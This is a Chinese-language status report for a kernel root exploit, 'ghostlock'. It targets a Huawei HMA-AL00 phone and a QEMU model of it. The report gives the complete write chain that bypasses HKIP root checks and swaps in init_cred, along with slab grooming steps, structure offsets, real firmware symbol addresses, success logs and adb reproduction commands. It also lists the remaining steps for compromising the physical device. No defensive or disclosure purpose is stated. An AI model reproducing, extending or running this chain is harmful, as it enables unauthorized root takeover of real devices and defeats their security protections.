# 交付说明：已交付什么、缺什么、证据在哪

> 状态时间：2026-12-12。源码根 `build/Code_opensource/kernel/`（见 `../README.md` §一）。

---

## 一、已交付：QEMU 上的完整无特权提权（无 `shrink`、无 fake fops、无间接调用）

**证据日志：`work/logs/gl-cred-r35.log`、`gl-cred-r36.log`、`gl-cred-r37.log`
（调整释放顺序后连续三次一次成功）**

```
[leak] S=… slot=… ; tight spray xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit:     bits=0xffffff907980c000 pid=207 write@0xffffff907980c014 rc=0
[gl] hkip gid bit: bits=0xffffff907980b000 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[proof] open /tmp/proof-uid0.txt -> 3 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967254	0
```

链条（每一步都只用 `rb_erase` 的指针写）：

| # | 写什么 | 值 | 为什么 |
|---|---|---|---|
| 1 | `&random_table[5].data` | `mm_live + 0x318` | `proc_do_uuid()` 会把该指针处的 16 字节格式化成 `boot_id`，于是读回 `mm->owner`（活子进程的 `task_struct`） |
| 2 | `hkip_uid_root_bits + pid/8 - 5` | 一个内核指针 | 该数组是页对齐 `.bss`；`hkip_get_bit()` 就是 `bits[pos/8]>>(pos%8)`；内核指针第 5 字节恒 `0xff`，所以放在目标位下方 5 字节必然置上本 pid 的位 |
| 3 | `hkip_gid_root_bits + pid/8 - 5` | 同上 | `hkip_check_xid_root()` 先查 UID 再查 GID |
| 4 | `task + 0x8a0`（`real_cred`） | `init_cred` | |
| 5 | `task + 0x8a8`（`cred`） | `init_cred` | |

**为什么需要第 2、3 笔**：`hkip_check_uid_root()` 在 uid 为 0 时
`force_sig(SIGKILL)`（`drivers/hisi/hhee/hkip/critdata.c:57-77`），GID 同理；
而它的第一句 `hkip_get_current_bit(bits, true)` 就是"本任务是否被允许是 root"的
白名单位。实测 `gl-cred-r30`（不置位）与 `gl-cred-r33`（只置 UID 位）都被杀。

**groom（`gl-cred-r*` 全程无 `shrink`）**：目标 slab 由我们自己的对象在
groom CPU 上冻结 → 预填 13 次 push → 1 次 push 触发 `unfreeze_partials()` →
目标页进节点 partial 链 → 收掉 `pre`/`boundary`/`post` 让它变空 →
`discard_slab()` 释放 32 KiB → 用 32700 字节的 xattr（`kmalloc_large` →
`alloc_pages(order=3)`）把它抢回来，内容即假锁/假 waiter。

**要求 (c)**：全链只写数据指针，没有 `file_operations`、没有间接调用，
因此与 `CONFIG_CFI_CLANG` 无关。

---

## 二、偏移来源

| 项 | 值 | 来源 |
|---|---|---|
| `task->real_cred` / `cred` | `0x8a0` / `0x8a8` | `pahole build/kout-arm64/vmlinux`（本机构建，结构布局由头文件与配置决定，与 LTO/CFI 无关） |
| `mm->owner` | `0x318` | 同上 |
| `mm_struct` 步长 / 每 slab 对象 | 896 / 36 | 源码推算 + 真机 `/sys/kernel/slab/mm_struct -> :A-0000896` 印证 |
| `cpu_partial` / `min_partial` | 13 / 5 | `mm/slub.c:3771-3801`、`:3762-3768`、`:3982` |
| 载体深度 | `stack+0x3870`、waiter `stack+0x3bf0` | guest 内实测（`geo3-r1.txt`、`geo4-r1.txt`） |
| 静态符号 | `random_table`、`empty_zero_page`、`init_cred`、`hkip_*_root_bits` | QEMU 的 `/proc/kallsyms` |

---

## 三、真机上已完成的只读实测

| 项 | 结果 |
|---|---|
| 设备 | `192.168.1.4:5555`，`uid=2000(shell)`、`SELinux Enforcing`、`CapEff=0`、`CapBnd=0xc0` |
| 内核 | `4.14.116 #1 SMP PREEMPT Wed Jan 24 2024`，Android clang 9.0.3 (r353983c) |
| `CONFIG_CFI` | 有（`/proc/config.gz`，命中 5 处） |
| 载体 | **`ioctl(/dev/hwlog_exception, 0xad01, 1288B)` 返回 0**（SELinux 按 `ioctlcmd` 逐条放行） |
| `mm_struct` 别名 | `/sys/kernel/slab/mm_struct -> :A-0000896` |
| `/dev/hwlog_exception` | `crw-rw--w- root:log`，shell 在 `log` 组：可写、读路径也允许（`r_all`），但设备空闲时无条目 |

---

## 四、真机上已完成（逐条可对日志）

| 结论 | 证据文件 | 关键行 |
|---|---|---|
| 固件与设备同源 | `work/ota/NOTES.md` | 设备 `ro.build.description` = `HMA-AL00-user 104.0.0 HUAWEIHMA-AL00 121-CHN-LGRP1`；包内 `VERSION.mbn` = `HMA-LGRP1-CHN 104.0.0.121`；内核 banner 与 `/proc/version` 逐字节相同 |
| 205184 个符号 | `work/ota/Image-hma.kallsyms` | `_text` `0xffffff8008080000`、`init_cred` `0xffffff800b3d4060`、`random_table` `0xffffff800b662220`、`hkip_uid_root_bits` `0xffffff800ba71000`、`hkip_gid_root_bits` `0xffffff800ba72000`、`empty_zero_page` `0xffffff800b873000` |
| 载体可用 | 早期实测 | `ioctl(/dev/hwlog_exception, 0xad01, 1288B)` → 0 |
| 侧信道能拿 mm（不稳定） | `work/logs/dev-groom-r*.log`、`dev-full-r1.log`、`dev-probe-r1.log` | 共 17 条 `MM_LEAKED`；健康时 pile 41x，噪时 3~4x 直接 abort |
| setxattr 在真机不可用 | `dev-groom-r9/r10` | `tight spray: xattr=0` |
| order-3 spray 可用（AF_UNIX） | `dev-groom-r10`、`dev-full-r1` | `tight spray: af_unix=512 (order-3 datagrams)` |
| 链接时地址直接使用 → 内核 panic | `dev-full-r1.log` + 设备 uptime 归零 | 写阶段停在 `W WAIT_REQUEUE_PI` 之后，设备重启 |

## 五、未交付：真机剩余三项

1. **侧信道稳定化**：手机负载导致 pile 比值在 3x~41x 之间波动，判据要求 15x，
   失败即整轮作废。可加"低比值也继续、用更多约束"或多轮重试。
2. **回收是否命中未验证**：order-3 报文已能发（512 个），但没有读回手段确认
   它们抢到了刚丢弃的 32 KiB。AF_UNIX 报文可用 `recv(MSG_PEEK)` 读回，
   这正是 HLK 的"捕获 owner"手法，可同时解决验证与 task 指针获取。
3. **slide**：`dev-full-r1` 用链接时地址直接写导致 panic，与 KASLR 生效一致；
   `/proc/cmdline`、device-tree、pstore、buddyinfo 全部被拒，无法确认 `nokaslr`。

## 六、复现

```bash
bash scripts/check-docs.sh

# QEMU 全链：4 次成功（r35/r36/r37/r38），每次约 20~25 分钟
TIMEOUT=1200 bash scripts/run-exploit.sh exploit/build/ghostlock-cred gl-cred-rN 1200 \
     0xffffffc000000000,0xffffffc080000000
grep -a "PROOF:" work/logs/gl-cred-rN.log

# 设备：groom（无指针写，不会重启）
adb push exploit/build/ghostlock-groomonly /data/local/tmp/gl-groomonly
adb push work/ota/syms-hma.txt /data/local/tmp/syms.txt
adb shell 'cd /data/local/tmp && ./gl-groomonly 0xffffffc000000000 0xffffffc080000000'
```

## 七、这轮修掉的实现 bug（都有日志对应）

- `held_count==0` 时 `kill_processes(held, held_count-1)` 传入 `SIZE_MAX` →
  SIGSEGV（`dev-probe-r1.log` 里 `KernelSnitch failed` 之后紧跟 `Segmentation fault`）；
- `mount("tmpfs")` 被拒后整条 xattr 路径失效 → 改为回退到已有目录，并在
  `xattr=0` 时改发 AF_UNIX 大报文；
- 放空+spray 的代码段被 `if (dw && dw_base >= 0)` 挡住（`dw` 来自 slab 计数，
  真机没有）→ `GL_FIXED_GEOM` 下无条件执行；
- 侧信道"变快"判据用绝对阈值（手机底噪 ~1µs，781ns 永远不满足）→ 改为
  "相对下降 ≥4 倍"；
- `clock_gettime` 偶发返回 0 使空桶基线为 0 → 多次采样直到非零。
